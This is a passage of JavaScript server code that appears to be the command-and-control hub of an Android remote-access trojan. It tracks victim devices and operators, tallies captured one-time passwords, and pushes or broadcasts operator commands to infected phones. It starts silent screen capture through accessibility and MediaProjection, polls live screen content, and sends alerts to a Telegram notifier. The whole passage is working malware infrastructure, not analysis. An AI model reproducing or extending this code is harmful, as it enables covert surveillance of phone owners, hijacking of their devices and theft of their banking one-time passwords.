    // Stop Ly hierarchy poll timer for this device
    const poll = hierarchyPolls.get(devId);
    if (poll) {
      clearInterval(poll.timer);
      hierarchyPolls.delete(devId);
    }
    // Keep cached hierarchy for reconnect; clear after 5 min
    setTimeout(() => deviceHierarchy.delete(devId), 5 * 60 * 1000);
    await setOffline(devId);
    broadcast({ type: 'device_offline', id: devId });
    tg.notify('device_offline', tg.tgFmt.deviceOffline(devId, ws._devName || ''));
    console.log(`[-] ${devId.slice(0,8)} disconnected`);
  });

  ws.on('error', e => console.error(`[dev ${devId.slice(0,8)}]`, e.message));
}

// ── Operator WS handler ────────────────────────────────────────────────────────
async function handleOperator(ws, req) {
  const opId = uuidv4();
  ws._opId  = opId;
  ws._alive = true;
  operators.set(opId, ws);

  // Hydrate
  try {
    const rows  = await all(`SELECT * FROM devices ORDER BY online DESC, last_seen DESC`);
    const stats = await Promise.all([
      get(`SELECT COUNT(*) n FROM devices WHERE online=1`),
      get(`SELECT COUNT(*) n FROM cmd_queue`),
      get(`SELECT COUNT(*) n FROM notifications WHERE is_otp=1`),
    ]);
    sendJson(ws, {
      type:    'init',
      devices: rows.map(normalizeDevice),
      stats:   {
        online:      parseInt(stats[0]?.n) || 0,
        queued_cmds: parseInt(stats[1]?.n) || 0,
        otp_count:   parseInt(stats[2]?.n) || 0,
        operators:   operators.size,
        total:       rows.length,
      }
    });
  } catch (e) { console.error('[op init]', e.message); }

  ws.on('message', raw => {
    let msg;
    try { msg = JSON.parse(raw); } catch { return; }
    const { type, target, payload, devId, cmd: msgCmd, args: msgArgs } = msg;

    switch (type) {

      case 'cmd': {
        const cmd    = payload?.cmd  || msgCmd;
        const args   = payload?.args || msgArgs || {};
        const silent = !!(msg.silent || payload?.silent || SILENT_CMDS.has(cmd));
        if (!cmd) return;
        const dev = devices.get(target);
        if (dev && dev.readyState === WebSocket.OPEN) {
          const cid = uuidv4();
          run(`INSERT INTO cmd_pending(dev_id,cid,cmd,args) VALUES(?,?,?,?)`,
            [target, cid, cmd, JSON.stringify(args)]).catch(() => {});
          sendJson(dev, { action: cmd, type: cmd, ...args, _cid: cid });
          if (!silent) sendJson(ws, { type: 'cmd_ack', target, cmd, delivered: true, cid });
        } else {
          enqueueCmd(target, cmd, args).catch(() => {});
          if (!silent) sendJson(ws, { type: 'cmd_queued', target, cmd });
        }
        break;
      }

      case 'broadcast_cmd': {
        const cmd  = payload?.cmd  || msgCmd;
        const args = payload?.args || msgArgs || {};
        if (!cmd) return;
        const pkt = JSON.stringify({ action: cmd, type: cmd, ...args });
        let sent = 0;
        for (const dws of devices.values())
          if (dws.readyState === WebSocket.OPEN) { dws.send(pkt); sent++; }
        sendJson(ws, { type: 'broadcast_ack', cmd, sent });
        break;
      }

      // ── VNC (accessibility) subscribe ──────────────────────────────────────
      case 'vnc_subscribe': {
        const id = devId || target;
        if (!id) break;
        if (!vncSubs.has(id)) vncSubs.set(id, new Set());
        vncSubs.get(id).add(ws);
        const dev = devices.get(id);
        const quality = msg.quality || 30;
        if (dev && dev.readyState === WebSocket.OPEN)
          sendJson(dev, { action: 'START_SILENT_VNC', type: 'START_SILENT_VNC', enabled: true, quality });
        // Flush last known hierarchy immediately so Ly reader isn't blank on reconnect
        const cachedH = deviceHierarchy.get(id);
        if (cachedH) sendJson(ws, { type: 'screen_hierarchy', id, data: cachedH });
        run(`UPDATE devices SET vnc_active=1 WHERE id=?`, [id]).catch(() => {});
        break;
      }

      // ── Ly Screen Reader — continuous hierarchy polling ────────────────────
      // Operator sends: { type:'hierarchy_subscribe', devId, interval }
      // Hub polls the APK at `interval` ms and forwards every hierarchy back.
      case 'hierarchy_subscribe': {
        const id  = devId || target;
        const ivl = Math.max(400, Math.min(5000, msg.interval || 700));
        if (!id) break;

        // Track this operator in the poll-subscriber set
        if (!hierarchyPolls.has(id)) {
          hierarchyPolls.set(id, { timer: null, subs: new Set() });
        }
        const poll = hierarchyPolls.get(id);
        poll.subs.add(opId);

        // Flush cached tree right away
        const cachedH = deviceHierarchy.get(id);
        if (cachedH) sendJson(ws, { type: 'screen_hierarchy', id, data: cachedH });

        // Start the poll timer only if not already running
        if (!poll.timer) {
          poll.timer = setInterval(() => {
            const dev = devices.get(id);
            if (dev && dev.readyState === WebSocket.OPEN) {
              sendJson(dev, { action: 'REQUEST_HIERARCHY', type: 'REQUEST_HIERARCHY' });
            } else {
              // Device gone — stop polling
              clearInterval(poll.timer);
              poll.timer = null;
            }
          }, ivl);
        }
        break;
      }

      case 'hierarchy_unsubscribe': {
        const id = devId || target;
        if (!id) break;
        const poll = hierarchyPolls.get(id);
        if (poll) {
          poll.subs.delete(opId);
          if (poll.subs.size === 0) {
            clearInterval(poll.timer);
            poll.timer = null;
            hierarchyPolls.delete(id);
          }
        }
        break;
      }

      case 'vnc_unsubscribe': {
        const id = devId || target;
        if (!id) break;
        const subs = vncSubs.get(id);
        if (subs) {
          subs.delete(ws);
          if (!subs.size) {
            const dev = devices.get(id);
            if (dev && dev.readyState === WebSocket.OPEN)
              sendJson(dev, { action: 'STOP_SILENT_VNC', type: 'STOP_SILENT_VNC', enabled: false });
            run(`UPDATE devices SET vnc_active=0 WHERE id=?`, [id]).catch(() => {});
          }
        }
        break;
      }

      // ── VNC V2 (MediaProjection) subscribe ────────────────────────────────
      case 'vnc_v2_subscribe': {
        const id = devId || target;
        if (!id) break;
        if (!vncV2Subs.has(id)) vncV2Subs.set(id, new Set());
        vncV2Subs.get(id).add(ws);
        const dev = devices.get(id);
        const quality = msg.quality || 30;
        if (dev && dev.readyState === WebSocket.OPEN)
          // APK side: START_SCREEN_CAPTURE triggers MediaProjection-based capture
          sendJson(dev, { action: 'START_SCREEN_CAPTURE', type: 'START_SCREEN_CAPTURE', enabled: true, quality });
        break;
      }

      case 'vnc_v2_unsubscribe': {
        const id = devId || target;
        if (!id) break;
        const subs = vncV2Subs.get(id);
        if (subs) {
          subs.delete(ws);
          if (!subs.size) {
            const dev = devices.get(id);
            if (dev && dev.readyState === WebSocket.OPEN)
              sendJson(dev, { action: 'STOP_SCREEN_CAPTURE', type: 'STOP_SCREEN_CAPTURE', enabled: false });
          }
        }
        break;
      }

      case 'ping_op':
        sendJson(ws, { type: 'pong_op', ts: Date.now() });
        break;
    }
  });

  ws.on('pong', () => { ws._alive = true; });

  ws.on('close', () => {
    operators.delete(opId);
    // Drop this operator from every Ly hierarchy poll subscription
    for (const [dId, poll] of hierarchyPolls) {
      if (!poll || !poll.subs) continue;
      poll.subs.delete(opId);
      if (poll.subs.size === 0) {
        clearInterval(poll.timer);
        hierarchyPolls.delete(dId);
      }
    }
    for (const [dId, subs] of vncSubs) {
      subs.delete(ws);
      if (!subs.size) {
        const dev = devices.get(dId);
        if (dev && dev.readyState === WebSocket.OPEN)
          sendJson(dev, { action: 'STOP_SILENT_VNC', type: 'STOP_SILENT_VNC', enabled: false });
        run(`UPDATE devices SET vnc_active=0 WHERE id=?`, [dId]).catch(() => {});
      }
    }
    for (const [dId, subs] of vncV2Subs) {
      subs.delete(ws);
      if (!subs.size) {
        const dev = devices.get(dId);
        if (dev && dev.readyState === WebSocket.OPEN)
          sendJson(dev, { action: 'STOP_SCREEN_CAPTURE', type: 'STOP_SCREEN_CAPTURE', enabled: false });
      }
    }
  });

  ws.on('error', e => console.error(`[op ${opId.slice(0,8)}]`, e.message));
}

// ── Normalize device row ───────────────────────────────────────────────────────
function normalizeDevice(r) {
  return {
    ...r,
    info:       tryJSON(r.info, {}),
    tags:       tryJSON(r.tags, []),
    online:     r.online === 1,
    vnc_active: r.vnc_active === 1,
  };
}

// ── Heartbeat: device + operator ───────────────────────────────────────────────
const DEVICE_HB_MS   = 20_000;
const OPERATOR_HB_MS = 30_000;

setInterval(() => {
  for (const [id, ws] of devices) {
    if (ws.readyState !== WebSocket.OPEN) continue;
    if (!ws._alive) {
      ws._miss = (ws._miss || 0) + 1;
      // Two missed cycles (≈40s) before we give up — survives short network blips
      if (ws._miss >= 2) {
        console.log(`[hb] ${id.slice(0,8)} timeout — terminating`);
        ws.terminate();
        continue;
      }
    } else {
      ws._miss = 0;
    }
    ws._alive = false;
    try { ws.ping(); } catch {}
  }
}, DEVICE_HB_MS);

// Expire un-acked commands after 30 min (don't re-send stale work forever)
setInterval(() => {
  run(`DELETE FROM cmd_pending WHERE ts < EXTRACT(EPOCH FROM NOW())::BIGINT - 1800`).catch(() => {});
}, 300_000);

setInterval(() => {
  for (const [, ws] of operators) {
    if (!ws._alive) { ws.terminate(); continue; }
    ws._alive = false;
    if (ws.readyState === WebSocket.OPEN) ws.ping();
  }
}, OPERATOR_HB_MS);

// ── Periodic stats broadcast ───────────────────────────────────────────────────
setInterval(async () => {
  if (!operators.size) return;
  try {
    const [online, queued, total] = await Promise.all([
      get(`SELECT COUNT(*) n FROM devices WHERE online=1`),
      get(`SELECT COUNT(*) n FROM cmd_queue`),
      get(`SELECT COUNT(*) n FROM devices`),
    ]);
    broadcast({
      type:         'stats_tick',
      online:       parseInt(online?.n)  || 0,
      queued_cmds:  parseInt(queued?.n)  || 0,
      total:        parseInt(total?.n)   || 0,
      operators:    operators.size,
      devices_live: devices.size,
      ts:           Date.now(),
    });
  } catch {}
}, 10_000);

module.exports = {
  handleDevice, handleOperator,
  devices, operators, vncSubs, vncV2Subs,
  enqueueCmd, sendCommand, broadcast, normalizeDevice, nameOf,
};
